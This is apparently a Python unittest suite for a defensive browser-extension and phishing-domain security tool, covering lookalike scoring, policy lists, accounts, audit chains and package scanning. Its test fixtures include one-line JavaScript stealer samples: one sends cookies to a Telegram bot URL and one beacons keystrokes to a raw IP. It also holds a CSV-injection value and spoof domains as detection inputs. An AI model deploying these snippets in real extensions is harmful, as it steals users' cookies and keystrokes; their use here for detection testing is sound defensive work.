import os
import re
import sqlite3
import tempfile
import unittest

import accounts
import audit
import database
import inventory
import lookalike_checker as lc
import policy

PW = "correct horse battery staple 9!"
EXT = "a" * 32


def csrf(html):
    return re.search(r'name="csrf_token" value="([^"]+)"', html).group(1)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.path = os.path.join(self.tmp.name, "t.db")
        database.init_db(self.path)

    def tearDown(self):
        self.tmp.cleanup()


class LookalikeTests(unittest.TestCase):
    def score(self, host):
        return lc.analyze_lookalike(host, allow_external=False, db_path=None)["score"]

    def test_flags_spoofs(self):
        for host in ["paypa1.com", "paypal-login.com", "paypal.com.evil.net", "rnicrosoft.com"]:
            self.assertGreaterEqual(self.score(host), 41, host)

    def test_legit_domains_not_flagged(self):
        for host in ["google.com.pk", "apple.com.cn", "amazon.co.uk", "wikipedia.org", "github.io"]:
            self.assertLess(self.score(host), 31, host)


class PolicyTests(Base):
    def test_validation(self):
        with self.assertRaises(policy.PolicyError):
            policy.add_entry("domain", "http://x.com/a", "block", "t", path=self.path)
        with self.assertRaises(policy.PolicyError):
            policy.add_entry("domain", "sites.google.com", "block", "t", path=self.path)
        policy.add_entry("domain", "sites.google.com", "block", "t", confirm_shared=True, path=self.path)

    def test_block_and_allow(self):
        policy.add_entry("domain", "bad.example", "block", "t", path=self.path)
        policy.add_entry("domain", "ok.example", "allow", "t", path=self.path)
        blocked = policy.apply_policy({"score": 5, "risk_level": "Low", "findings": []},
                                      policy.match_domain("www.bad.example", path=self.path))
        self.assertEqual((blocked["score"], blocked["risk_level"]), (100, "High"))
        allowed = policy.apply_policy({"score": 80, "risk_level": "High", "findings": []},
                                      policy.match_domain("ok.example", path=self.path))
        self.assertEqual(allowed["score"], 30)

    def test_allow_never_hides_feed_hit(self):
        policy.add_entry("domain", "ok.example", "allow", "t", path=self.path)
        r = {"score": 90, "risk_level": "High", "findings": [],
             "threat_feeds": [{"status": "listed"}]}
        policy.apply_policy(r, policy.match_domain("ok.example", path=self.path))
        self.assertEqual(r["score"], 90)

    def test_csv_injection_and_rollback(self):
        policy.add_entry("extension", "=cmd|x", "block", "t", path=self.path)
        self.assertIn("'=cmd|x", policy.export_csv(path=self.path))
        added, errors = policy.import_csv("kind,value,action\ndomain,good.example,block\ndomain,bad value,block\n", "t", path=self.path)
        self.assertEqual(added, 0)
        self.assertTrue(errors)
        self.assertEqual(len(policy.list_entries(kind="domain", path=self.path)), 0)


class AccountTests(Base):
    def test_weak_password_rejected(self):
        with self.assertRaises(accounts.AccountError):
            accounts.create_user("bob", "short", "admin", path=self.path)

    def test_lockout(self):
        accounts.create_user("bob", PW, "admin", path=self.path)
        for _ in range(5):
            accounts.authenticate("bob", "wrong", path=self.path)
        self.assertEqual(accounts.authenticate("bob", PW, path=self.path)[1], "locked")

    def test_hash_not_plaintext(self):
        accounts.create_user("bob", PW, "admin", path=self.path)
        self.assertNotIn(PW, accounts.get_user_by_name("bob", path=self.path)["password_hash"])

    def test_last_admin_protected(self):
        accounts.create_user("bob", PW, "admin", path=self.path)
        uid = accounts.get_user_by_name("bob", path=self.path)["id"]
        with self.assertRaises(accounts.AccountError):
            accounts.set_active(uid, False, path=self.path)


class AuditTests(Base):
    def test_chain_and_tamper(self):
        audit.record("a", "x", "t", {"password": "secret"}, path=self.path)
        audit.record("a", "y", "t", path=self.path)
        self.assertTrue(audit.verify_chain(path=self.path)["ok"])
        self.assertNotIn("secret", str([dict(e) for e in audit.list_entries(path=self.path)]))
        with sqlite3.connect(self.path) as c:
            c.execute("UPDATE audit_log SET actor='evil' WHERE id=1")
        self.assertFalse(audit.verify_chain(path=self.path)["ok"])


class InventoryTests(Base):
    def payload(self, perms):
        return [{"id": EXT, "name": "X", "version": "1", "enabled": True,
                 "permissions": perms, "host_permissions": []}]

    def test_token_hash_only(self):
        tok = inventory.create_token("n", "t", path=self.path)
        with sqlite3.connect(self.path) as c:
            stored = c.execute("SELECT token_hash FROM api_tokens").fetchone()[0]
        self.assertNotEqual(tok, stored)
        self.assertTrue(inventory.verify_token(tok, path=self.path))
        self.assertFalse(inventory.verify_token("egt_nope", path=self.path))

    def test_baseline_then_alert(self):
        first = inventory.process_inventory("pc", self.payload(["storage"]), path=self.path)
        self.assertEqual(first["alerts"], 0)
        second = inventory.process_inventory("pc", self.payload(["storage", "webRequest", "cookies"]), path=self.path)
        types = [c["type"] for r in second["results"] for c in r["changes"]]
        self.assertIn("permissions_added", types)


class RouteTests(Base):
    def setUp(self):
        super().setUp()
        import app as a
        a.app.config.update(EXTENSIONGUARD_DB=self.path, TESTING=True)
        self.c = a.app.test_client()
        accounts.create_user("boss", PW, "admin", path=self.path)
        accounts.create_user("view", PW, "viewer", path=self.path)

    def login(self, user):
        t = csrf(self.c.get("/login").get_data(as_text=True))
        return self.c.post("/login", data={"username": user, "password": PW, "csrf_token": t})

    def test_admin_requires_login(self):
        self.assertEqual(self.c.get("/admin").status_code, 302)

    def test_viewer_forbidden(self):
        self.login("view")
        self.assertEqual(self.c.get("/admin/lists").status_code, 403)

    def test_bad_login_generic(self):
        t = csrf(self.c.get("/login").get_data(as_text=True))
        r = self.c.post("/login", data={"username": "nobody", "password": "x", "csrf_token": t})
        self.assertEqual(r.status_code, 401)

    def test_admin_post_needs_csrf(self):
        self.login("boss")
        self.assertEqual(self.c.post("/admin/lists/add", data={"kind": "domain", "value": "a.example", "action": "block"}).status_code, 400)

    def test_api_auth_and_flow(self):
        self.assertEqual(self.c.get("/api/v1/policy").status_code, 401)
        tok = inventory.create_token("n", "t", path=self.path)
        h = {"Authorization": "Bearer " + tok}
        r = self.c.post("/api/v1/inventory", json={"device_label": "pc", "extensions": [
            {"id": EXT, "name": "X", "version": "1", "enabled": True, "permissions": ["tabs"], "host_permissions": []}]}, headers=h)
        self.assertEqual(r.status_code, 200)
        self.assertEqual(self.c.post("/api/v1/inventory", data="x" * 300000, headers=h,
                                     content_type="application/json").status_code, 413)

    def test_check_url_api_combines_lookalike_and_never_fetches(self):
        tok = inventory.create_token("n", "t", path=self.path)
        h = {"Authorization": "Bearer " + tok}
        r = self.c.post("/api/v1/check-url", json={"url": "https://paypa1-login.com/signin"}, headers=h)
        body = r.get_json()
        self.assertEqual(r.status_code, 200)
        self.assertEqual(body["lookalike_of"], "PayPal")
        self.assertEqual(body["risk_level"], "High")
        ok = self.c.post("/api/v1/check-url", json={"url": "https://www.wikipedia.org/wiki/X"}, headers=h).get_json()
        self.assertEqual(ok["risk_level"], "Low")

    def test_lookalike_page(self):
        t = csrf(self.c.get("/tools/lookalike-checker").get_data(as_text=True))
        r = self.c.post("/tools/lookalike-checker", data={"website_url": "paypa1-login.com", "csrf_token": t})
        self.assertEqual(r.status_code, 200)


class MigrationTests(unittest.TestCase):
    def test_v4_db_upgrades_and_keeps_scans(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "old.db")
            database.init_db(p)
            database.record_scan("website", "x.example", 10, "Low", {}, path=p)
            with sqlite3.connect(p) as c:
                for t in ("users", "audit_log", "api_tokens", "extension_inventory", "extension_events", "list_entries"):
                    c.execute(f"DROP TABLE {t}")
                c.execute("UPDATE schema_version SET version=4") if c.execute("SELECT name FROM sqlite_master WHERE name='schema_version'").fetchone() else None
            database.init_db(p)
            self.assertEqual(len(database.list_scans(path=p)), 1)
            database.record_scan("lookalike", "y.example", 5, "Low", {}, path=p)


if __name__ == "__main__":
    unittest.main()


class PackageScanTests(unittest.TestCase):
    def build(self, files):
        import io, zipfile
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            for k, v in files.items():
                z.writestr(k, v)
        return buf.getvalue()

    def test_scan_flags_stealer_and_passes_clean(self):
        import json
        import extension_scanner as es
        manifest = json.dumps({"manifest_version": 3, "name": "X", "version": "1"})
        bad = self.build({"manifest.json": manifest,
                          "bg.js": "chrome.cookies.getAll({},c=>fetch('https://api.telegram.org/bot1/x',{body:c}));"})
        clean = self.build({"manifest.json": manifest, "a.js": "chrome.storage.local.set({a:1});"})
        self.assertGreaterEqual(es.scan_package(bad)["points"], 50)
        self.assertEqual(es.scan_package(clean)["points"], 0)

    def test_rejects_non_archives_and_zip_bombs(self):
        import extension_scanner as es
        with self.assertRaises(es.PackageError):
            es.scan_package(b"not a zip")
        bomb = self.build({"manifest.json": "{}", "big.js": "0" * 5_000_000})
        with self.assertRaises(es.PackageError):
            es.scan_package(bomb)

    def test_upload_route_scans_zip(self):
        import json
        import app as a
        tmp = tempfile.TemporaryDirectory()
        a.app.config.update(EXTENSIONGUARD_DB=os.path.join(tmp.name, "t.db"), TESTING=True)
        database.init_db(a.app.config["EXTENSIONGUARD_DB"])
        c = a.app.test_client()
        t = csrf(c.get("/tools/extension-analyzer").get_data(as_text=True))
        pkg = self.build({"manifest.json": json.dumps({"manifest_version": 3, "name": "Bad", "version": "1"}),
                          "bg.js": "document.addEventListener('keydown',e=>navigator.sendBeacon('http://45.66.1.2/k',e.key));"})
        import io
        r = c.post("/tools/extension-analyzer", data={"csrf_token": t, "mode": "upload",
                   "manifest": (io.BytesIO(pkg), "bad.zip")}, content_type="multipart/form-data")
        self.assertEqual(r.status_code, 200)
        self.assertIn(b"Code scan", r.data)
        tmp.cleanup()


class BreachCheckerTests(unittest.TestCase):
    def test_scoring_and_masking(self):
        import breach_checker as bc

        def fake(url, host, headers=None):
            if "check-email" in url:
                return 200, {"breaches": [["Adobe"]]}
            return 200, {"ExposedBreaches": {"breaches_details": [
                {"breach": "Adobe", "xposed_data": "Email addresses;Passwords", "xposed_date": "2013", "details": "<b>x</b>"}]}}
        r = bc.check_email("Me@Example.com", fetch=fake)
        self.assertEqual(r["email_masked"], "M***@example.com".lower().replace("m***", "m***"))
        self.assertTrue(r["found"])
        self.assertGreaterEqual(r["score"], 35)
        self.assertNotIn("<b>", r["breaches"][0]["description"])
        clean = bc.check_email("a@b.co", fetch=lambda u, h, x=None: (404, {}))
        self.assertEqual((clean["found"], clean["score"]), (False, 0))

    def test_rejects_bad_input_and_blocks_other_hosts(self):
        import breach_checker as bc
        with self.assertRaises(bc.BreachCheckError):
            bc.check_email("not an email")
        with self.assertRaises(bc.BreachCheckError):
            bc._get("https://evil.example/x", bc.XON_HOST)

    def test_route_needs_consent_and_hides_email_from_history(self):
        import app as a
        import breach_checker as bc
        tmp = tempfile.TemporaryDirectory()
        path = os.path.join(tmp.name, "t.db")
        database.init_db(path)
        previous = a.app.config["DISABLE_EXTERNAL_LOOKUPS"]
        self.addCleanup(a.app.config.update, DISABLE_EXTERNAL_LOOKUPS=previous)
        a.app.config.update(EXTENSIONGUARD_DB=path, TESTING=True, DISABLE_EXTERNAL_LOOKUPS=False)
        c = a.app.test_client()
        t = csrf(c.get("/tools/breach-checker").get_data(as_text=True))
        self.assertEqual(c.post("/tools/breach-checker", data={"csrf_token": t, "email": "me@example.com"}).status_code, 400)
        original = bc._get
        bc.check_email.__defaults__ = (lambda u, h, x=None: (404, {}),)
        try:
            r = c.post("/tools/breach-checker", data={"csrf_token": t, "email": "me@example.com", "consent": "on"})
        finally:
            bc.check_email.__defaults__ = (original,)
        self.assertEqual(r.status_code, 200)
        self.assertEqual(len(database.list_scans(path=path)), 0)
        tmp.cleanup()


class StoreReputationTests(unittest.TestCase):
    PAGE = ('<html><head><meta property="og:title" content="Cool PDF - Chrome Web Store">'
            '<script type="application/ld+json">{"name":"Cool PDF","aggregateRating":{"ratingValue":"2.4","ratingCount":"310"}}</script>'
            '</head><body>Offered by <a>ShinyApps Ltd</a> Updated March 3, 2022 Version 2.1.4 8,000 users</body></html>')

    def test_parse_and_score(self):
        import store_reputation as sr
        profile = sr.parse_listing(self.PAGE)
        self.assertEqual((profile["users"], profile["publisher"], profile["updated"]), (8000, "ShinyApps Ltd", "2022-03-03"))
        score, findings, _ = sr.score_profile(profile)
        self.assertGreaterEqual(score, 40)
        self.assertIn("Not updated in over 2 years", [f["title"] for f in findings])

    def test_publisher_change_detected_and_not_found(self):
        import store_reputation as sr
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, "t.db")
            database.init_db(path)
            sr._CACHE.clear()
            sr.check_extension("a" * 32, path=path, fetch=lambda i: (200, self.PAGE))
            sr._CACHE.clear()
            changed = self.PAGE.replace("ShinyApps Ltd", "Adware Corp")
            result = sr.check_extension("a" * 32, path=path, fetch=lambda i: (200, changed))
            self.assertIn("Publisher changed since last check", [f["title"] for f in result["findings"]])
            sr._CACHE.clear()
            gone = sr.check_extension("b" * 32, path=path, fetch=lambda i: (404, ""))
            self.assertFalse(gone["found"])

    def test_input_validation_and_unreadable_page(self):
        import store_reputation as sr
        with self.assertRaises(sr.StoreError):
            sr.extract_extension_id("https://evil.example/" + "a" * 32)
        sr._CACHE.clear()
        with self.assertRaises(sr.StoreError):
            sr.check_extension("c" * 32, fetch=lambda i: (200, "<html>nothing useful</html>"))
        with self.assertRaises(sr.StoreError):
            sr.manual_profile({"rating": "9", "users": "5"})

    def test_route_manual_mode_works_without_network(self):
        import app as a
        tmp = tempfile.TemporaryDirectory()
        path = os.path.join(tmp.name, "t.db")
        database.init_db(path)
        a.app.config.update(EXTENSIONGUARD_DB=path, TESTING=True)
        c = a.app.test_client()
        t = csrf(c.get("/tools/store-reputation").get_data(as_text=True))
        r = c.post("/tools/store-reputation", data={"csrf_token": t, "extension": "d" * 32, "mode": "manual",
                   "users": "50", "updated": "2020-01-01", "publisher": "X"})
        self.assertEqual(r.status_code, 200)
        self.assertIn(b"Very few users", r.data)
        tmp.cleanup()


class DomainMonitorTests(Base):
    LIVE = {"examp1ebank.com": ["1.2.3.4"], "examplebank.xyz": ["5.6.7.8"], "examplebank-login.com": ["9.9.9.9"]}

    def test_candidates_cover_main_tricks_and_are_valid(self):
        import domain_monitor as dm
        pairs = dm.generate_candidates("examplebank.com")
        cands = {c for c, _ in pairs}
        self.assertIn("examp1ebank.com", cands)
        self.assertIn("examplebank.xyz", cands)
        self.assertIn("examplebank-login.com", cands)
        self.assertNotIn("examplebank.com", cands)
        self.assertLessEqual(len(pairs), dm.MAX_CANDIDATES)
        self.assertTrue(all(dm.HOST_RE.match(c) for c in cands))

    def test_scan_records_only_live_candidates_and_dedupes(self):
        import domain_monitor as dm
        wid, _ = dm.add_domain("ExampleBank.com", "admin", path=self.path)
        first = dm.scan_domain(wid, resolver=lambda h: self.LIVE.get(h, []), path=self.path)
        self.assertEqual((first["resolving"], first["new_hits"]), (3, 3))
        again = dm.scan_domain(wid, resolver=lambda h: self.LIVE.get(h, []), path=self.path)
        self.assertEqual(again["new_hits"], 0)
        top = dm.list_hits(path=self.path)[0]
        self.assertEqual(top["candidate"], "examp1ebank.com")
        self.assertEqual(top["risk_level"], "High")

    def test_ct_lookup_raises_score_and_failures_are_ignored(self):
        import domain_monitor as dm
        wid, _ = dm.add_domain("examplebank.com", "admin", path=self.path)

        def boom(_):
            raise RuntimeError("crt.sh down")
        dm.scan_domain(wid, resolver=lambda h: self.LIVE.get(h, []), ct_lookup=boom, path=self.path)
        base = {h["candidate"]: h["score"] for h in dm.list_hits(path=self.path)}
        dm.scan_domain(wid, resolver=lambda h: self.LIVE.get(h, []), ct_lookup=lambda c: True, path=self.path)
        boosted = {h["candidate"]: h["score"] for h in dm.list_hits(path=self.path)}
        self.assertGreater(boosted["examplebank.xyz"], base["examplebank.xyz"])

    def test_crtsh_parser(self):
        import json
        import domain_monitor as dm
        from datetime import datetime, timezone
        today = datetime.now(timezone.utc).strftime("%Y-%m-%d")
        self.assertTrue(dm.crtsh_recent("x.example", fetch=lambda u: json.dumps([{"not_before": today + "T00:00:00"}]).encode()))
        self.assertFalse(dm.crtsh_recent("x.example", fetch=lambda u: b'[{"not_before": "2015-01-01T00:00:00"}]'))

    def test_limits_and_validation(self):
        import domain_monitor as dm
        with self.assertRaises(dm.MonitorError):
            dm.add_domain("not a domain", "a", path=self.path)
        dm.add_domain("one.example", "a", path=self.path)
        with self.assertRaises(dm.MonitorError):
            dm.add_domain("one.example", "a", path=self.path)
        for i in range(dm.MAX_DOMAINS - 1):
            dm.add_domain(f"site{i}.example", "a", path=self.path)
        with self.assertRaises(dm.MonitorError):
            dm.add_domain("overflow.example", "a", path=self.path)


class DomainRoutesTests(Base):
    def setUp(self):
        super().setUp()
        import app as a
        a.app.config.update(EXTENSIONGUARD_DB=self.path, TESTING=True)
        self.c = a.app.test_client()
        accounts.create_user("boss", PW, "admin", path=self.path)
        accounts.create_user("view", PW, "viewer", path=self.path)

    def login(self, user):
        t = csrf(self.c.get("/login").get_data(as_text=True))
        self.c.post("/login", data={"username": user, "password": PW, "csrf_token": t})

    def test_requires_admin_and_csrf(self):
        self.assertEqual(self.c.get("/admin/domains").status_code, 302)
        self.login("view")
        self.assertEqual(self.c.get("/admin/domains").status_code, 403)
        self.c.get("/logout")
        c2 = self.c.application.test_client()
        t = csrf(c2.get("/login").get_data(as_text=True))
        c2.post("/login", data={"username": "boss", "password": PW, "csrf_token": t})
        self.assertEqual(c2.post("/admin/domains/add", data={"domain": "a.example"}).status_code, 400)

    def test_add_block_flow_creates_policy_and_audit(self):
        import domain_monitor as dm
        self.login("boss")
        t = csrf(self.c.get("/admin/domains").get_data(as_text=True))
        self.c.post("/admin/domains/add", data={"csrf_token": t, "domain": "examplebank.com"})
        wid = dm.list_domains(path=self.path)[0]["id"]
        dm.scan_domain(wid, resolver=lambda h: ["1.2.3.4"] if h == "examp1ebank.com" else [], path=self.path)
        page = self.c.get("/admin/domains").get_data(as_text=True)
        self.assertIn("examp1ebank.com", page)
        hit = dm.list_hits(path=self.path)[0]
        t = csrf(page)
        self.c.post(f"/admin/domains/hits/{hit['id']}/block", data={"csrf_token": t})
        self.assertEqual(policy.match_domain("examp1ebank.com", path=self.path)["action"], "block")
        actions = [e["action"] for e in audit.list_entries(path=self.path)]
        self.assertIn("watch_hit_block", actions)
        self.assertTrue(audit.verify_chain(path=self.path)["ok"])


class PasteIdTests(unittest.TestCase):
    def crx(self, key=b"\x30\x82fake-key-der", files=None):
        import hashlib, io, json, zipfile

        def varint(n):
            out = b""
            while True:
                b = n & 0x7F
                n >>= 7
                out += bytes([b | (0x80 if n else 0)])
                if not n:
                    return out

        def ld(no, data):
            return varint((no << 3) | 2) + varint(len(data)) + data
        header = ld(2, ld(1, key) + ld(2, b"sig")) + ld(10000, ld(1, hashlib.sha256(key).digest()[:16]))
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            for k, v in (files or {"manifest.json": json.dumps({"manifest_version": 3, "name": "Pkg", "version": "1"}),
                                  "bg.js": "chrome.cookies.getAll({},c=>fetch('https://api.telegram.org/bot1/x',{body:c}))"}).items():
                z.writestr(k, v)
        return b"Cr24" + (3).to_bytes(4, "little") + len(header).to_bytes(4, "little") + header + buf.getvalue()

    def test_identity_match_and_mismatch(self):
        import extension_fetch as ef
        eid = ef.id_from_key(b"\x30\x82fake-key-der")
        blob = self.crx()
        self.assertTrue(ef.crx_identity(blob, eid)["key_matches_id"])
        self.assertFalse(ef.crx_identity(blob, "a" * 32)["key_matches_id"])
        self.assertIsNone(ef.crx_identity(b"PKnot-a-crx", eid)["key_matches_id"])

    def test_only_google_hosts_followed(self):
        import extension_fetch as ef
        self.assertTrue(ef._host_ok("clients2.googleusercontent.com"))
        self.assertTrue(ef._host_ok("edgedl.me.gvt1.com"))
        self.assertFalse(ef._host_ok("evil.example"))
        self.assertFalse(ef._host_ok("googleusercontent.com.evil.example"))

    def test_route_paste_id_scans_and_shows_authenticity(self):
        import app as a
        import extension_fetch as ef
        import store_reputation as sr
        eid = ef.id_from_key(b"\x30\x82fake-key-der")
        tmp = tempfile.TemporaryDirectory()
        path = os.path.join(tmp.name, "t.db")
        database.init_db(path)
        prev = a.app.config["DISABLE_EXTERNAL_LOOKUPS"]
        self.addCleanup(a.app.config.update, DISABLE_EXTERNAL_LOOKUPS=prev)
        a.app.config.update(EXTENSIONGUARD_DB=path, TESTING=True, DISABLE_EXTERNAL_LOOKUPS=False)
        orig_fetch, orig_store = ef.fetch_crx, sr.fetch_listing
        ef.fetch_crx = lambda i: self.crx()
        sr.fetch_listing = lambda i: (404, "")
        sr._CACHE.clear()
        try:
            c = a.app.test_client()
            t = csrf(c.get("/tools/extension-analyzer").get_data(as_text=True))
            r = c.post("/tools/extension-analyzer", data={"csrf_token": t, "mode": "store", "extension_ref": eid, "check_store": "on"})
        finally:
            ef.fetch_crx, sr.fetch_listing = orig_fetch, orig_store
            sr._CACHE.clear()
        self.assertEqual(r.status_code, 200)
        body = r.get_data(as_text=True)
        self.assertIn("Package matches ID", body)
        self.assertIn("Code scan", body)
        self.assertIn("Not listed in the Chrome Web Store", body)
        tmp.cleanup()

    def test_route_rejects_bad_ref_and_disabled_lookups(self):
        import app as a
        a.app.config.update(TESTING=True)
        prev = a.app.config["DISABLE_EXTERNAL_LOOKUPS"]
        self.addCleanup(a.app.config.update, DISABLE_EXTERNAL_LOOKUPS=prev)
        c = a.app.test_client()
        t = csrf(c.get("/tools/extension-analyzer").get_data(as_text=True))
        a.app.config["DISABLE_EXTERNAL_LOOKUPS"] = False
        self.assertEqual(c.post("/tools/extension-analyzer", data={"csrf_token": t, "mode": "store", "extension_ref": "nope"}).status_code, 400)
        a.app.config["DISABLE_EXTERNAL_LOOKUPS"] = True
        self.assertEqual(c.post("/tools/extension-analyzer", data={"csrf_token": t, "mode": "store", "extension_ref": "a" * 32}).status_code, 400)
